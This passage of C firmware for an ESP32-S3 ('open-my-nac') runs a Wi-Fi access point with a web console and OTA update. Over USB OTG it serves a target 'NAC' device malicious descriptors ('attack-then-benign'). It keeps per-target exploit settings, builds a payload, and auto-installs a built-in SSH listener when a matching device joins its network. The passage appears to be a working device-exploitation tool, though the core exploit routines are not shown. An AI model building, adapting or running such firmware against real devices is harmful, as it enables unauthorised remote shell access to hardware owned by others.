            char *s = malloc(strlen(rest) + 1);
            if (!s) RET("sta: oom");
            else {
                snprintf(s, strlen(rest) + 1, "%s", rest);
                /* remember so we auto-rejoin on next boot */
                char ssid_part[33] = "", pass_part[65] = "";
                const char *sp2 = strchr(rest, ' ');
                if (sp2) {
                    snprintf(ssid_part, sizeof ssid_part, "%.*s", (int)(sp2 - rest), rest);
                    snprintf(pass_part, sizeof pass_part, "%s", sp2 + 1);
                } else {
                    snprintf(ssid_part, sizeof ssid_part, "%s", rest);
                }
                nvs_handle_t sh;
                if (nvs_open("openmy", NVS_READWRITE, &sh) == ESP_OK) {
                    nvs_set_str(sh, "sta_ssid", ssid_part);
                    nvs_set_str(sh, "sta_pass", pass_part);
                    nvs_commit(sh); nvs_close(sh);
                }
                xTaskCreate(sta_task, "sta", 6144, s, 5, NULL);
                RET("sta: scanning (see log)");
            }
        }
    } else if (!strcmp(kw, "log")) {
        if (!strcmp(rest, "clear")) {
            xSemaphoreTake(g_log_mx, portMAX_DELAY);
            g_log_w = 0;
            xSemaphoreGive(g_log_mx);
            RET("log cleared");
        }
        RET("log clear");
    } else {
        /* not a command -> proxy input. NB: RET() only FORMATS out, it does
         * not return! */
        int proxied = 0;
        if (g_px_sock >= 0) {
            char pb[192];
            int n = snprintf(pb, sizeof pb, "%s\n", b);
            if (send(g_px_sock, pb, (size_t) n, 0) == n) {
                NLOG("exec: '%s' -> proxy fd %d", kw, g_px_sock);
                RET("\xc2\xbb proxied %d B", n);
                proxied = 1;
            } else {
                NLOG("exec: '%s' -> send failed (fd %d)", kw, g_px_sock);
            }
        }
        if (!proxied) RET("?: unknown command (help)");
    }
#undef RET
}

/* ================= HTTP ================= */

#if defined(__GNUC__) || defined(__clang__)
/* IDF 5.3 names EMBED symbols from the file basename: www/index.html ->
 * _binary_index_html_{start,end} (no directory prefix) */
extern const uint8_t _binary_index_html_start[] asm("_binary_index_html_start");
extern const uint8_t _binary_index_html_end[]   asm("_binary_index_html_end");
#else
extern const uint8_t _binary_index_html_start[];
extern const uint8_t _binary_index_html_end[];
#endif

static esp_err_t h_root(httpd_req_t *r)
{
    httpd_resp_set_type(r, "text/html");
    httpd_resp_set_hdr(r, "Cache-Control", "no-store");   /* phones cached the old page */
    return httpd_resp_send(r, (const char *) _binary_index_html_start,
                           (ssize_t) (_binary_index_html_end -
                                      _binary_index_html_start));
}

static esp_err_t h_api_get(httpd_req_t *r)
{
    uint32_t since = 0;
    char q[64];
    if (httpd_req_get_url_query_str(r, q, sizeof q) == ESP_OK) {
        char v[12];
        if (httpd_query_key_value(q, "since", v, sizeof v) == ESP_OK)
            since = (uint32_t) strtoul(v, NULL, 0);
    }

    /* snapshot log lines on the heap: 12.8 KB would smash the httpd stack */
    char *lines = malloc((size_t) 100 * NAC_LOG_TEXT);
    size_t cap = 16384;
    char *js = malloc(cap);
    if (!lines || !js) {
        free(lines); free(js);
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, NULL);
        return ESP_OK;
    }

    char macs[18] = "-";
    if (g_nac_mac_set) snprintf(macs, sizeof macs, MACSTR, MAC2STR(g_nac_mac));
    xSemaphoreTake(g_log_mx, portMAX_DELAY);
    uint32_t w = g_log_w;
    uint32_t start = (w > since + 100) ? (w - 100) : since;
    uint32_t nlines = 0;
    for (uint32_t i = start; i < w && nlines < 100; i++) {
        snprintf(lines + (size_t) nlines * NAC_LOG_TEXT, NAC_LOG_TEXT, "%s",
                 g_log[i % NAC_LOG_LINES]);
        nlines++;
    }
    xSemaphoreGive(g_log_mx);
    if (!js) { httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, NULL); return ESP_OK; }
    size_t n = (size_t) snprintf(js, cap,
        "{\"vid\":%u,\"pid\":%u,\"helper\":\"0x%08x\",\"helper4\":\"0x%08x\","
        "\"armed\":%s,\"cfgcb\":%u,\"mounted\":%s,\"blob\":%u,\"cfg\":%u,"
        "\"proxy\":\"%s\",\"sta\":%s,\"inst\":\"%s\",\"istep\":\"%s\","
        "\"kit\":%u,\"seq\":%u,\"boot\":%u,\"auto\":%s,\"fw\":\"%s\","
        "\"nacmac\":\"%s\",\"nacip\":\"%s\",\"nacon\":%s,\"arch\":\"%s\","
        "\"kernel\":\"%s\",\"slot\":\"%s\"",

        (unsigned)(g_view.dev[8] | g_view.dev[9] << 8),
        (unsigned)(g_view.dev[10] | g_view.dev[11] << 8),
        (unsigned) g_helper,
        (unsigned) g_helper4,
        s_cfg_cb_calls < NAC_SERVE_CALLS ? "true" : "false",
        (unsigned) s_cfg_cb_calls, s_mounted ? "true" : "false",
        (unsigned) g_view.file_len, (unsigned) g_view.cfg_len,
        g_px_sock >= 0 ? g_px_host : "off",
        g_sta_on ? "true" : "false",
        inst_state_str(), g_inst_step,
        (unsigned) NAC_KIT_LEN,
        (unsigned) w,
        (unsigned) s_boot_n,
        g_auto ? "true" : "false",
        NAC_FW_VERSION,
        macs, g_nac_ip, g_nac_on ? "true" : "false",
        g_nac_arch[0] ? g_nac_arch : "?",
        g_nac_kernel[0] ? g_nac_kernel : "?",
        boot_slot());
    n = strlen(js);
    snprintf(js + n, cap - n, ",\"log\":[");
    n = strlen(js);
    for (uint32_t i = 0; i < nlines; i++) {
        char esc[NAC_LOG_TEXT * 2 + 16];
        jesc(esc, sizeof esc, lines + (size_t) i * NAC_LOG_TEXT);
        n = strlen(js);
        snprintf(js + n, cap - n, "%s{\"i\":%u,\"t\":\"%s\"}",
                 i ? "," : "", (unsigned)(start + i), esc);
        n = strlen(js);
    }
    n = strlen(js);
    snprintf(js + n, cap - n, "]}");
    n = strlen(js);
    httpd_resp_set_type(r, "application/json");
    httpd_resp_set_hdr(r, "Cache-Control", "no-store");
    httpd_resp_send_chunk(r, js, (ssize_t) n);
    httpd_resp_send_chunk(r, NULL, 0);
    free(js); free(lines);
    return ESP_OK;
}

/* naive quoted-string extractor: "key" : "value" */
static const char *json_val(const char *b, const char *key)
{
    char pat[24];
    snprintf(pat, sizeof pat, "\"%s\"", key);
    const char *p = strstr(b, pat);
    if (!p) return NULL;
    p = strchr(p + strlen(pat), ':');
    if (!p) return NULL;
    p++;
    while (*p == ' ') p++;
    return p;
}

static int json_str(const char *b, const char *key, char *dst, size_t n)
{
    const char *p = json_val(b, key);
    if (!p || *p != '"') return -1;
    p++;
    size_t i = 0;
    while (*p && *p != '"' && i + 1 < n) {
        if (*p == '\\' && p[1]) p++;
        dst[i++] = *p++;
    }
    dst[i] = 0;
    return (int) i;
}

/* ================= web OTA (POST /update) =================
 * Stream the upload into the INACTIVE slot; esp_ota_end() validates the
 * image, boot partition switches, reboot ~800 ms later so the browser sees
 * the reply. USB untouched: the NAC only sees a re-enumeration. */

#define OTA_BUF_SZ  4096
#define OTA_MIN_SZ  (256u * 1024u)
#define OTA_MAX_SZ  0x7b0000u          /* one slot */

static bool s_ota_busy;

static esp_err_t h_update(httpd_req_t *r)
{
    int total = (int) r->content_len;

    if (s_ota_busy) {
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, "ota busy\n");
        return ESP_OK;
    }
    if (total < (int) OTA_MIN_SZ || (uint32_t) total > OTA_MAX_SZ) {
        httpd_resp_send_err(r, HTTPD_400_BAD_REQUEST, "bad content-length\n");
        return ESP_OK;
    }
    const esp_partition_t *part = esp_ota_get_next_update_partition(NULL);
    if (!part) {
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, "no ota slot\n");
        return ESP_OK;
    }
    if ((uint32_t) total > part->size) {
        httpd_resp_send_err(r, HTTPD_400_BAD_REQUEST, "image larger than slot\n");
        return ESP_OK;
    }

    NLOG("ota: %u B -> %s @ 0x%08x", (unsigned) total, part->label,
         (unsigned) part->address);

    char *buf = malloc(OTA_BUF_SZ);
    if (!buf) {
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, "oom\n");
        return ESP_OK;
    }

    esp_ota_handle_t h;
    esp_err_t e = esp_ota_begin(part, (size_t) total, &h);
    if (e != ESP_OK) {
        NLOG("ota: begin failed: %s", esp_err_to_name(e));
        free(buf);
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, "ota begin\n");
        return ESP_OK;
    }
    s_ota_busy = true;

    int remain = total;
    while (remain > 0) {
        int n = httpd_req_recv(r, buf, remain < OTA_BUF_SZ ? remain : OTA_BUF_SZ);
        if (n == HTTPD_SOCK_ERR_TIMEOUT) continue;
        if (n <= 0) { NLOG("ota: recv stopped at %d B (rc %d)", total - remain, n);
                      e = ESP_FAIL; break; }
        e = esp_ota_write(h, buf, (size_t) n);
        if (e) { NLOG("ota: write failed at %d B: %s", total - remain,
                      esp_err_to_name(e)); break; }
        remain -= n;
    }
    free(buf);

    if (e) esp_ota_abort(h);
    else   e = esp_ota_end(h);          /* image validation happens here */

    if (e) {
        NLOG("ota: FAILED: %s", esp_err_to_name(e));
        s_ota_busy = false;
        httpd_resp_send_err(r, HTTPD_500_INTERNAL_SERVER_ERROR, "ota failed\n");
        return ESP_OK;
    }

    e = esp_ota_set_boot_partition(part);
    if (e) NLOG("ota: boot-partition set failed: %s", esp_err_to_name(e));
    else   NLOG("ota: ok - booting %s in 800 ms", part->label);

    s_ota_busy = false;
    /* One reply in ONE send: httpd_resp_send stamps Content-Length from the
     * length of the first call only, so splitting the JSON across several
     * sendstr calls declares a short Content-Length and the browser ends up
     * parsing a truncated body as a failure. Build the whole reply first. */
    char resp[80];
    snprintf(resp, sizeof resp, "{\"ok\":true,\"partition\":\"%s\"}", part->label);
    httpd_resp_set_type(r, "application/json");
    httpd_resp_sendstr(r, resp);
    vTaskDelay(pdMS_TO_TICKS(800));
    esp_restart();
    return ESP_OK;                      /* not reached */
}

static esp_err_t h_api_post(httpd_req_t *r)
{
    char body[512];
    int rd = httpd_req_recv(r, body, sizeof body - 1);
    body[rd > 0 ? rd : 0] = 0;

    static uint32_t s_post_n;              /* one POST can run the handler twice - log uri/method/clen/rd */
    NLOG("post#%u uri=%s m=%d clen=%d rd=%d", (unsigned) ++s_post_n, r->uri,
         (int) r->method, (int) r->content_len, rd);

    char text[256] = "";
    json_str(body, "text", text, sizeof text);

    char out[384];
    nac_exec(text, out, sizeof out);

    char esc[832];
    jesc(esc, sizeof esc, out);
    char *resp = malloc(1024);
    if (resp) {
        snprintf(resp, 1024, "{\"out\":\"%s\"}", esc);
        httpd_resp_set_type(r, "application/json");
        httpd_resp_send(r, resp, (ssize_t) strlen(resp));
        free(resp);
    } else {
        httpd_resp_sendstr(r, "{\"out\":\"oom\"}");
    }
    return ESP_OK;
}

/* ================= wifi ================= */

static void wifi_init(void)
{
    esp_err_t e = nvs_flash_init();
    if (e == ESP_ERR_NVS_NO_FREE_PAGES || e == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        nvs_flash_erase();
        nvs_flash_init();
    }
    ESP_ERROR_CHECK(esp_netif_init());
    ESP_ERROR_CHECK(esp_event_loop_create_default());
    esp_netif_create_default_wifi_ap();
    esp_netif_create_default_wifi_sta();

    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    ESP_ERROR_CHECK(esp_wifi_init(&cfg));

    ESP_ERROR_CHECK(esp_event_handler_instance_register(
        WIFI_EVENT, ESP_EVENT_ANY_ID, wifi_ev_handler, NULL, NULL));
    ESP_ERROR_CHECK(esp_event_handler_instance_register(
        IP_EVENT, IP_EVENT_STA_GOT_IP, wifi_ev_handler, NULL, NULL));
    ESP_ERROR_CHECK(esp_event_handler_instance_register(
        IP_EVENT, IP_EVENT_AP_STAIPASSIGNED, wifi_ev_handler, NULL, NULL));

    wifi_config_t ap;
    memset(&ap, 0, sizeof ap);
    snprintf((char *) ap.ap.ssid, sizeof ap.ap.ssid, "%s", NAC_AP_SSID);
    snprintf((char *) ap.ap.password, sizeof ap.ap.password, "%s", NAC_AP_PASS);
    ap.ap.channel = 1;
    ap.ap.max_connection = 4;
    ap.ap.authmode = WIFI_AUTH_WPA2_PSK;

    ESP_ERROR_CHECK(esp_wifi_set_mode(WIFI_MODE_AP));
    ESP_ERROR_CHECK(esp_wifi_set_config(WIFI_IF_AP, &ap));
    ESP_ERROR_CHECK(esp_wifi_start());
    esp_wifi_set_max_tx_power(NAC_WIFI_TX_025DBM);
}

/* ================= USB device stack =================
 * esp_tinyusb owns the PHY (grabbed from the S3 USB-Serial-JTAG mux), the
 * OTG interrupt and the tud_task loop. Its descriptors_control.c cbs are
 * patched TU_ATTR_WEAK (tools/patch_tusb.py) so our strong ones below win -
 * the config cb is what serves attack-then-benign after NAC_SERVE_CALLS. */

/* ================= auto-install trigger ================= */

static void auto_install_maybe(const uint8_t *mac, const esp_ip4_addr_t *ip)
{
    if (!g_auto || g_auto_fired) return;
    int oui = nac_oui_index(mac);
    if (oui < 0) return;                             /* not a NAC OUI */
    if (g_inst == INST_RUNNING) return;
    char nip[46];
    snprintf(nip, sizeof nip, IPSTR, IP2STR(ip));
    char *cs = malloc(strlen(nip) + 1);
    if (!cs) return;
    strcpy(cs, nip);
    g_auto_fired = true;
    NLOG("auto-install: NAC (" MACSTR ") = %s [oui #%d %02x:%02x:%02x] -> install",
         MAC2STR(mac), nip, oui, mac[0], mac[1], mac[2]);
    xTaskCreate(install_task, "inst", 8192, cs, 5, NULL);
}

/* ================= app ================= */

void app_main(void)
{
    /* nvs must be initialized BEFORE any restore below */
    esp_err_t ne = nvs_flash_init();
    if (ne == ESP_ERR_NVS_NO_FREE_PAGES || ne == ESP_ERR_NVS_NEW_VERSION_FOUND) {
        nvs_flash_erase();
        nvs_flash_init();
    }

    g_log_mx = xSemaphoreCreateMutex();
    g_prev_log = esp_log_set_vprintf(log_vprintf);

    /* crash diary: remember why we booted, and why the PREVIOUS boot ended */
    s_reason_now  = esp_reset_reason();
    s_reason_prev = (s_rtcboot.magic == RTCB_MAGIC)
                      ? (esp_reset_reason_t) s_rtcboot.prev_reason
                      : ESP_RST_POWERON;
    if (s_rtcboot.magic != RTCB_MAGIC) s_rtcboot.boots = 0;
    s_rtcboot.prev_reason = (uint8_t) s_reason_now;
    s_rtcboot.magic       = RTCB_MAGIC;
    s_boot_n              = ++s_rtcboot.boots;

    /* fw change (OTA or reflash): drop the per-card exploit settings when the
     * stored version differs (or is absent) so the firmware preset takes over
     * - a stale helper or a stale combo is the classic misfire. LED/STA/auto
     * survive, and the version key is written only when it changes (no
     * per-boot flash wear). A same-version OTA keeps its settings. */
    {
        nvs_handle_t hv;
        if (nvs_open("openmy", NVS_READWRITE, &hv) == ESP_OK) {
            char ver[16] = "";
            size_t vlen = sizeof ver;
            if (nvs_get_str(hv, "fwver", ver, &vlen) != ESP_OK) ver[0] = 0;
            if (!ver[0] || strcmp(ver, NAC_FW_VERSION) != 0) {
                if (ver[0])
                    NLOG("fw %s -> %s: combo/helper/eps reset to preset",
                         ver, NAC_FW_VERSION);
                nvs_erase_key(hv, "combo");
                nvs_erase_key(hv, "helper");
                nvs_erase_key(hv, "helper4");
                nvs_erase_key(hv, "epsi");
                nvs_erase_key(hv, "eps4");
                nvs_set_str(hv, "fwver", NAC_FW_VERSION);
                nvs_commit(hv);
            }
            nvs_close(hv);
        }
    }

    /* NVS: helper address + auto flag */
    nvs_handle_t nh;
    if (nvs_open("openmy", NVS_READONLY, &nh) == ESP_OK) {
        uint32_t hp = 0, h4 = 0;
        uint8_t au = 1;
        uint32_t ep = 0, e4 = 0;
        if (nvs_get_u32(nh, "helper", &hp) == ESP_OK && hp) g_helper = hp;
        if (nvs_get_u32(nh, "helper4", &h4) == ESP_OK && h4) g_helper4 = h4;
        if (nvs_get_u32(nh, "epsi", &ep) == ESP_OK && ep >= 10 && ep <= 64)
            g_nac_eps = ep;
        if (nvs_get_u32(nh, "eps4", &e4) == ESP_OK && e4 >= 10 && e4 <= 64)
            g_nac_eps4 = e4;
        uint8_t cb = 255;
        if (nvs_get_u8(nh, "combo", &cb) == ESP_OK && cb <= 1) g_combo = cb;
        if (nvs_get_u8(nh, "auto", &au) == ESP_OK) g_auto = (au != 0);
        nvs_close(nh);
    }
    const char *err = payload_build();
    if (err) {
        NLOG("boot payload build failed: %s", err);
        err = payload_build();
        if (err) NLOG("boot default payload build failed: %s", err);
    }

    wifi_init();

    /* STA auto-reconnect: reuse the same sta_task path the "sta" command
     * uses, if creds were saved - AP stays up (APSTA), only STA is added. */
    {
        nvs_handle_t sh;
        if (nvs_open("openmy", NVS_READONLY, &sh) == ESP_OK) {
            char ssid[33] = "", pass[65] = "";
            size_t slen = sizeof ssid, plen = sizeof pass;
            if (nvs_get_str(sh, "sta_ssid", ssid, &slen) == ESP_OK && ssid[0]) {
                nvs_get_str(sh, "sta_pass", pass, &plen);
                char *s = malloc(strlen(ssid) + 1 + strlen(pass) + 1);
                if (s) {
                    sprintf(s, "%s %s", ssid, pass);
                    NLOG("sta: auto-reconnect to saved '%s'", ssid);
                    xTaskCreate(sta_task, "sta", 6144, s, 5, NULL);
                }
            }
            nvs_close(sh);
        }
    }

    led_init();

    httpd_config_t hc = HTTPD_DEFAULT_CONFIG();
    hc.max_uri_handlers = 4;
    hc.stack_size = 6144;
    /* link-flap hardening: when the NAC wifi leaves/joins, browser polls die
       half-open and clog the socket pool - LRU purge evicts the stuck one
       instead of stalling the UI. (Do NOT raise max_open_sockets here: this
       sdkconfig's LWIP_MAX_SOCKETS caps it at 7; a larger value makes
       httpd_start fail with ESP_ERR_INVALID_ARG -> abort -> boot loop.) */
    hc.lru_purge_enable = true;
    httpd_handle_t hd = NULL;
    ESP_ERROR_CHECK(httpd_start(&hd, &hc));

    static const httpd_uri_t uris[] = {
        { .uri = "/",       .method = HTTP_GET,  .handler = h_root,    .user_ctx = NULL },
        { .uri = "/api",    .method = HTTP_GET,  .handler = h_api_get, .user_ctx = NULL },
        { .uri = "/api",    .method = HTTP_POST, .handler = h_api_post,.user_ctx = NULL },
        { .uri = "/update", .method = HTTP_POST, .handler = h_update,  .user_ctx = NULL },
    };
    for (size_t i = 0; i < sizeof uris / sizeof uris[0]; i++)
        httpd_register_uri_handler(hd, &uris[i]);

    tinyusb_config_t tc = TINYUSB_DEFAULT_CONFIG();
    tc.descriptor.device = (const tusb_desc_device_t *)g_view.dev;
    tc.descriptor.full_speed_config = g_view.cfg;
    esp_err_t te = tinyusb_driver_install(&tc);
    if (te != ESP_OK) NLOG("tusb: driver install FAILED: %d", (int) te);
    else              NLOG("tusb: driver installed (phy+task) - device stack running");

    NLOG("==================================================");
    NLOG("open-my-nac up: ap \"%s\" / \"%s\"  ->  http://192.168.4.1",
         NAC_AP_SSID, NAC_AP_PASS);
    NLOG("boot #%u  reset: %s  (previous boot ended by: %s)",
         (unsigned) s_boot_n, reset_reason_str(s_reason_now),
         reset_reason_str(s_reason_prev));
    NLOG("fw v%s  slot %s", NAC_FW_VERSION, boot_slot());
    NLOG("helper: c0=0x%08x c1=0x%08x  serves: %d  payload: built-in ssh listener",
         (unsigned) g_helper, (unsigned) g_helper4, NAC_SERVE_CALLS);
    NLOG("plug the OTG port into the target");
    NLOG("==================================================");
}
